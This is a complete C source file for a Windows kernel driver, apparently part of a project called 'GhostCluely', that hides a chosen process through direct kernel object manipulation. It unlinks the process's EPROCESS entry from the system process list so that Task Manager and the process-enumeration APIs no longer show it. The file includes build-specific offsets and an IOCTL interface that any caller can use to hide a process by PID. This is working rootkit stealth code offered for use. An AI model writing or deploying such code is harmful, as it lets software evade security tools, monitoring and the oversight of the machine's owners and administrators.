/*
 * GhostCluely kernel driver: DKOM process hider (Windows 10/11 x64, WDM).
 *
 * The driver unlinks a requested EPROCESS from PsActiveProcessHead's
 * ActiveProcessLinks list so Task Manager, EnumProcesses and
 * NtQuerySystemInformation(ProcessInformation) no longer report the process.
 * Because unlinking already hides the process from the system list, no SSDT
 * hook is required (Phase 4.2 of Project GhostCluely). All hidden entries are
 * re-linked when the driver unloads.
 *
 * EPROCESS field offsets are specific to the Windows build. Verify with:
 *     dt nt!_EPROCESS UniqueProcessId ActiveProcessLinks
 * and override at compile time if the defaults do not match:
 *     /DGHOST_EPROCESS_UNIQUE_PROCESS_ID_OFFSET=0x... 
 *     /DGHOST_EPROCESS_ACTIVE_PROCESS_LINKS_OFFSET=0x...
 */

#include <ntddk.h>

#define DEVICE_NAME L"\\Device\\GhostCluely"
#define SYMLINK_NAME L"\\DosDevices\\GhostCluely"
#define GHOST_POOL_TAG 'HstG'

/* CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS) */
#define IOCTL_GHOST_HIDE_PROCESS \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS)

/* Defaults verified for Windows 10 22H2 / Windows 11 22H2 x64. */
#ifndef GHOST_EPROCESS_UNIQUE_PROCESS_ID_OFFSET
#define GHOST_EPROCESS_UNIQUE_PROCESS_ID_OFFSET 0x440
#endif
#ifndef GHOST_EPROCESS_ACTIVE_PROCESS_LINKS_OFFSET
#define GHOST_EPROCESS_ACTIVE_PROCESS_LINKS_OFFSET 0x448
#endif

typedef struct _GHOST_HIDDEN_ENTRY {
    LIST_ENTRY ListEntry;
    LIST_ENTRY *ProcessLinks;
    LIST_ENTRY SavedLinks;
    ULONG ProcessId;
} GHOST_HIDDEN_ENTRY;

static LIST_ENTRY g_HiddenList;
static KSPIN_LOCK g_HiddenLock;
static PDEVICE_OBJECT g_DeviceObject;
static LIST_ENTRY *g_SystemListHead;

static LIST_ENTRY *GhostProcessLinks(PEPROCESS Process)
{
    return (LIST_ENTRY *)((PUCHAR)Process + GHOST_EPROCESS_ACTIVE_PROCESS_LINKS_OFFSET);
}

static ULONG GhostProcessIdFromLinks(LIST_ENTRY *Links)
{
    PUCHAR process = (PUCHAR)Links - GHOST_EPROCESS_ACTIVE_PROCESS_LINKS_OFFSET;
    return *(ULONG *)(process + GHOST_EPROCESS_UNIQUE_PROCESS_ID_OFFSET);
}

/* Walks the system process list captured at driver load (System process links
 * stay valid because PID 4 can never be hidden). */
static PEPROCESS GhostFindProcess(ULONG TargetPid)
{
    LIST_ENTRY *cursor;
    ULONG i;

    if (g_SystemListHead == NULL || g_SystemListHead->Flink == NULL) {
        return NULL;
    }
    cursor = g_SystemListHead->Flink;
    for (i = 0; i < 65536 && cursor != NULL && cursor != g_SystemListHead; ++i) {
        if (GhostProcessIdFromLinks(cursor) == TargetPid) {
            return (PEPROCESS)((PUCHAR)cursor - GHOST_EPROCESS_ACTIVE_PROCESS_LINKS_OFFSET);
        }
        cursor = cursor->Flink;
    }
    return NULL;
}

static NTSTATUS GhostHideProcess(ULONG ProcessId)
{
    KIRQL oldIrql;
    PLIST_ENTRY item;
    GHOST_HIDDEN_ENTRY *entry;
    LIST_ENTRY *links;
    PEPROCESS process;

    if (ProcessId <= 4) {
        return STATUS_INVALID_PARAMETER;
    }

    KeAcquireSpinLock(&g_HiddenLock, &oldIrql);
    for (item = g_HiddenList.Flink; item != &g_HiddenList; item = item->Flink) {
        GHOST_HIDDEN_ENTRY *existing =
            CONTAINING_RECORD(item, GHOST_HIDDEN_ENTRY, ListEntry);
        if (existing->ProcessId == ProcessId) {
            KeReleaseSpinLock(&g_HiddenLock, oldIrql);
            return STATUS_SUCCESS;
        }
    }
    KeReleaseSpinLock(&g_HiddenLock, oldIrql);

    process = GhostFindProcess(ProcessId);
    if (process == NULL) {
        return STATUS_NOT_FOUND;
    }
    links = GhostProcessLinks(process);
    if (links->Flink == NULL || links->Blink == NULL) {
        return STATUS_UNSUCCESSFUL;
    }

    entry = (GHOST_HIDDEN_ENTRY *)ExAllocatePool2(
        POOL_FLAG_NON_PAGED, sizeof(GHOST_HIDDEN_ENTRY), GHOST_POOL_TAG);
    if (entry == NULL) {
        return STATUS_INSUFFICIENT_RESOURCES;
    }
    entry->ProcessLinks = links;
    entry->SavedLinks.Flink = links->Flink;
    entry->SavedLinks.Blink = links->Blink;
    entry->ProcessId = ProcessId;

    KeAcquireSpinLock(&g_HiddenLock, &oldIrql);
    RemoveEntryList(links);
    links->Flink = NULL;
    links->Blink = NULL;
    InsertTailList(&g_HiddenList, &entry->ListEntry);
    KeReleaseSpinLock(&g_HiddenLock, oldIrql);

    return STATUS_SUCCESS;
}

static VOID GhostRestoreAll(VOID)
{
    KIRQL oldIrql;

    KeAcquireSpinLock(&g_HiddenLock, &oldIrql);
    while (!IsListEmpty(&g_HiddenList)) {
        PLIST_ENTRY item = RemoveHeadList(&g_HiddenList);
        GHOST_HIDDEN_ENTRY *entry =
            CONTAINING_RECORD(item, GHOST_HIDDEN_ENTRY, ListEntry);
        LIST_ENTRY *links = entry->ProcessLinks;
        LIST_ENTRY saved = entry->SavedLinks;

        if (links != NULL && saved.Flink != NULL && saved.Blink != NULL) {
            links->Flink = saved.Flink;
            links->Blink = saved.Blink;
            saved.Flink->Blink = links;
            saved.Blink->Flink = links;
        }
        ExFreePoolWithTag(entry, GHOST_POOL_TAG);
    }
    KeReleaseSpinLock(&g_HiddenLock, oldIrql);
}

static NTSTATUS GhostDispatchCreateClose(
    PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);
    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_SUCCESS;
}

static NTSTATUS GhostDispatchDeviceControl(
    PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(Irp);
    NTSTATUS status = STATUS_INVALID_DEVICE_REQUEST;

    UNREFERENCED_PARAMETER(DeviceObject);

    if (stack->MajorFunction == IRP_MJ_DEVICE_CONTROL &&
        stack->Parameters.DeviceIoControl.IoControlCode == IOCTL_GHOST_HIDE_PROCESS) {
        if (stack->Parameters.DeviceIoControl.InputBufferLength < sizeof(ULONG) ||
            Irp->AssociatedIrp.SystemBuffer == NULL) {
            status = STATUS_BUFFER_TOO_SMALL;
        } else {
            ULONG pid = *(ULONG *)Irp->AssociatedIrp.SystemBuffer;
            status = GhostHideProcess(pid);
        }
    }

    Irp->IoStatus.Status = status;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return status;
}

static VOID GhostDriverUnload(PDRIVER_OBJECT DriverObject)
{
    UNICODE_STRING symbolicLink;

    UNREFERENCED_PARAMETER(DriverObject);

    GhostRestoreAll();
    RtlInitUnicodeString(&symbolicLink, SYMLINK_NAME);
    IoDeleteSymbolicLink(&symbolicLink);
    if (g_DeviceObject != NULL) {
        IoDeleteDevice(g_DeviceObject);
        g_DeviceObject = NULL;
    }
}

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath)
{
    UNICODE_STRING deviceName;
    UNICODE_STRING symbolicLink;
    PDEVICE_OBJECT deviceObject = NULL;
    NTSTATUS status;

    UNREFERENCED_PARAMETER(RegistryPath);

    InitializeListHead(&g_HiddenList);
    KeInitializeSpinLock(&g_HiddenLock);
    g_SystemListHead = GhostProcessLinks(PsGetCurrentProcess());

    RtlInitUnicodeString(&deviceName, DEVICE_NAME);
    status = IoCreateDevice(
        DriverObject,
        0,
        &deviceName,
        FILE_DEVICE_UNKNOWN,
        FILE_DEVICE_SECURE_OPEN,
        FALSE,
        &deviceObject);
    if (!NT_SUCCESS(status)) {
        return status;
    }

    RtlInitUnicodeString(&symbolicLink, SYMLINK_NAME);
    status = IoCreateSymbolicLink(&symbolicLink, &deviceName);
    if (!NT_SUCCESS(status)) {
        IoDeleteDevice(deviceObject);
        return status;
    }

    g_DeviceObject = deviceObject;
    DriverObject->MajorFunction[IRP_MJ_CREATE] = GhostDispatchCreateClose;
    DriverObject->MajorFunction[IRP_MJ_CLOSE] = GhostDispatchCreateClose;
    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = GhostDispatchDeviceControl;
    DriverObject->DriverUnload = GhostDriverUnload;

    return STATUS_SUCCESS;
}
